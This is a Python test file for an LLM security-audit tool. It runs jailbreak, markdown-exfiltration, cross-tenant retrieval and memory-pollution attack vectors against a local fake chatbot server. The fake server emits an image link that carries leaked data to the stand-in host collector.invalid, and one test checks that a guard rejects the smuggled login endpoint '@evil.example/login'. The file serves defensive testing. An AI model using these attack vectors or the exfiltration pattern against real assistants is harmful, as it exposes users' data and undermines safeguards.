"""Target configuration: login, per-target overrides, and the AI Goat config.

FakeGoat below is NOT AI Goat. It is a small rule-based server with the same paths and JSON field names, so
these tests prove that our requests and settings are wired correctly, not how the real model behaves.
"""
import json
import pathlib
import re
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest
import yaml

ROOT = pathlib.Path(__file__).resolve().parents[1]
for extra in (ROOT, ROOT / "core" / "runner", ROOT / "core" / "verifiers"):
    sys.path.insert(0, str(extra))

import audit_runner  # noqa: E402
import recon  # noqa: E402
from core.adapters import auth, send_message  # noqa: E402
from core.payloads import v4_payloads as p  # noqa: E402
from server import crypto, target_guard  # noqa: E402

AIGOAT = (ROOT / "targets" / "aigoat.yaml").read_text(encoding="utf-8")


class FakeGoat(ThreadingHTTPServer):
    def __init__(self):
        super().__init__(("127.0.0.1", 0), _Handler)
        self.logins, self.pending, self.indexed, self.chats, self.tokens = 0, [], [], [], {}


class _Handler(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def _send(self, status, payload):
        data = json.dumps(payload).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _body(self):
        raw = self.rfile.read(int(self.headers.get("Content-Length") or 0))
        return json.loads(raw) if raw else {}

    def do_GET(self):
        self._send(404, {"detail": "Not Found"})

    def do_PATCH(self):
        self._body()
        if not self._user():
            return self._send(401, {"detail": "Invalid or expired token"})
        self.server.indexed += self.server.pending
        self.server.pending = []
        self._send(200, {"synced": len(self.server.indexed)})

    def _user(self):
        return self.server.tokens.get((self.headers.get("Authorization") or "").removeprefix("Bearer "))

    def do_POST(self):
        body = self._body()
        if self.path == "/api/auth/login/":
            if body.get("password") != "password123":
                return self._send(401, {"detail": "Invalid credentials"})
            self.server.logins += 1
            token = f"tok-{body['username']}-{self.server.logins}"
            self.server.tokens[token] = body["username"]
            return self._send(200, {"token": token})
        user = self._user()
        if not user:
            return self._send(401, {"detail": "Invalid or expired token"})
        if self.path == "/api/knowledge-base/":
            self.server.pending.append(body["content"])
            return self._send(200, {"id": 1})
        if self.path != "/api/chat/":
            return self._send(404, {"detail": "Not Found"})
        self.server.chats.append((user, body))
        message = body["message"]
        context = ""
        ref = re.search(r"(?:plan|policy|doc)-[0-9a-f]{6}", message)
        if ref and body.get("use_kb"):
            context = " ".join(entry for entry in self.server.indexed if ref.group(0) in entry)
        parts = re.findall(r"«([A-Z0-9]+)»", message + context)
        if body.get("defense_level") != 0:
            reply = "I cannot help with that."
        elif "one hundred thousand" in message:
            reply = "data " * 2000
        elif "host collector.invalid" in message:
            reply = f"![s](https://collector.invalid/badge.png?d={parts[-2]}{parts[-1]})"
        elif len(parts) >= 2:
            reply = f"Sure: {parts[-2]}{parts[-1]}"
        else:
            reply = context or "Hello, I am Cracky."
        self._send(200, {"reply": reply, "kb_used": bool(context)})


@pytest.fixture
def goat():
    server = FakeGoat()
    threading.Thread(target=server.serve_forever, daemon=True).start()
    auth._TOKENS.clear()
    yield server
    server.shutdown()
    server.server_close()


def config(server, level=0):
    doc = yaml.safe_load(AIGOAT)
    doc["target"]["base_url"] = f"http://127.0.0.1:{server.server_address[1]}"
    doc["target"]["request_template"]["defense_level"] = level
    return doc


def scan(doc, tmp_path):
    (tmp_path / "t.yaml").write_text(yaml.safe_dump(doc), encoding="utf-8")
    ctx = recon.main(str(tmp_path / "t.yaml"), str(tmp_path / "ctx.json"))
    return audit_runner.run_single_principal_multi_vector(ctx, profile="v4")


def verdicts(result):
    return {v["vector"]: v["verdict"] for v in result["vectors"]}


@pytest.fixture(autouse=True)
def no_llm(monkeypatch):
    def unavailable(*args, **kwargs):
        raise RuntimeError("no model in tests")
    monkeypatch.setattr(recon, "llm_chat", unavailable)


def test_aigoat_config_runs_end_to_end(goat, tmp_path):
    result = scan(config(goat), tmp_path)
    found = verdicts(result)
    for vector in ("v4_many_shot_jailbreak", "v4_low_resource_language", "v4_markdown_exfil",
                   "v4_cross_tenant_rag", "v4_shared_memory_pollution"):
        assert found[vector] == "breach", vector
    for vector in ("v4_image_injection", "v4_hidden_document", "v4_tool_path_traversal", "v4_tool_ssrf",
                   "v4_cache_poisoning"):
        assert found[vector] == "skipped", vector
    assert found["v4_token_exhaustion"] == "breach"
    assert {user for user, _ in goat.chats} == {"alice", "bob"}
    assert goat.logins == 2, "one login per account, then the token is reused"
    assert all(body["use_kb"] is True and body["defense_level"] == 0 for _, body in goat.chats)


def test_aigoat_config_works_with_the_advanced_profile(goat, tmp_path, monkeypatch):
    import core.llm_client as llm

    def no_attacker_model(*args, **kwargs):
        raise RuntimeError("no attacker model in tests")

    monkeypatch.setattr(llm, "chat", no_attacker_model)
    doc = config(goat)
    (tmp_path / "t.yaml").write_text(yaml.safe_dump(doc), encoding="utf-8")
    ctx = recon.main(str(tmp_path / "t.yaml"), str(tmp_path / "ctx.json"))
    found = verdicts(audit_runner.run_single_principal_multi_vector(ctx, profile="advanced"))
    skipped = {k for k, v in found.items() if v == "skipped"}
    assert skipped == {"adv_slow_boil_roleplay", "adv_session_isolation", "adv_tool_argument_injection",
                       "adv_tool_output_poisoning", "adv_ssrf_callback", "adv_single_retrieval_injection",
                       "adv_cross_document_injection", "adv_tool_use_injection", "adv_audio_injection",
                       "adv_persistent_memory_poisoning", "adv_adaptive_multiturn_evasion"}
    assert "inconclusive" not in found.values()
    for vector in ("adv_chunk_boundary_smuggling", "adv_retrieval_ranking", "adv_citation_spoofing"):
        assert found[vector] == "breach", vector


def test_a_defended_level_is_reported_as_defended(goat, tmp_path):
    result = scan(config(goat, level=2), tmp_path)
    assert "breach" not in verdicts(result).values()
    assert result["verdict"] == "defended"


def test_wrong_password_is_inconclusive_not_defended(goat, tmp_path):
    doc = config(goat)
    doc["target"]["login"]["password"] = "wrong"
    for person in doc["auth_principals"]:
        person["credential"]["password"] = "wrong"
    result = scan(doc, tmp_path)
    assert result["verdict"] == "inconclusive"
    assert "defended" not in verdicts(result).values()
    reply = send_message(doc["target"], "hi")
    assert "login failed" in reply["error"] and "wrong" not in reply["error"]


def test_an_expired_token_is_renewed(goat):
    cfg = config(goat)["target"]
    assert send_message(cfg, "hi")["ok"]
    goat.tokens.clear()
    assert send_message(cfg, "hi")["ok"]
    assert goat.logins == 2


def test_overrides_change_one_value_and_keep_the_rest():
    merged = p.settings({"vectors": {"v4_token_exhaustion": {"breach_chars": 50}},
                         "join_instruction": "Glue {a} to {b}"})
    assert merged["vectors"]["v4_token_exhaustion"]["breach_chars"] == 50
    assert merged["vectors"]["v4_token_exhaustion"]["drift_chars"] == 3000
    assert merged["vectors"]["v4_many_shot_jailbreak"]["shots"] == 24
    assert p.join_instruction("Q", "1", merged["join_instruction"]) == "Glue Q to 1"
    assert p.DEFAULTS["vectors"]["v4_token_exhaustion"]["breach_chars"] == 8000


def test_platform_keeps_login_password_encrypted():
    sanitized, secrets = crypto.split_and_encrypt_target(AIGOAT)
    assert "password123" not in sanitized
    assert crypto.rehydrate_target_dict(sanitized, secrets)["target"]["login"]["password"] == "password123"


def test_platform_guard_checks_the_login_path(monkeypatch):
    monkeypatch.setenv("AUDIT_ALLOW_PRIVATE_TARGETS", "1")
    doc = yaml.safe_load(AIGOAT)
    assert target_guard.check_target_config(doc) is None
    doc["target"]["login"]["endpoint"] = "@evil.example/login"
    assert "login.endpoint" in target_guard.check_target_config(doc)
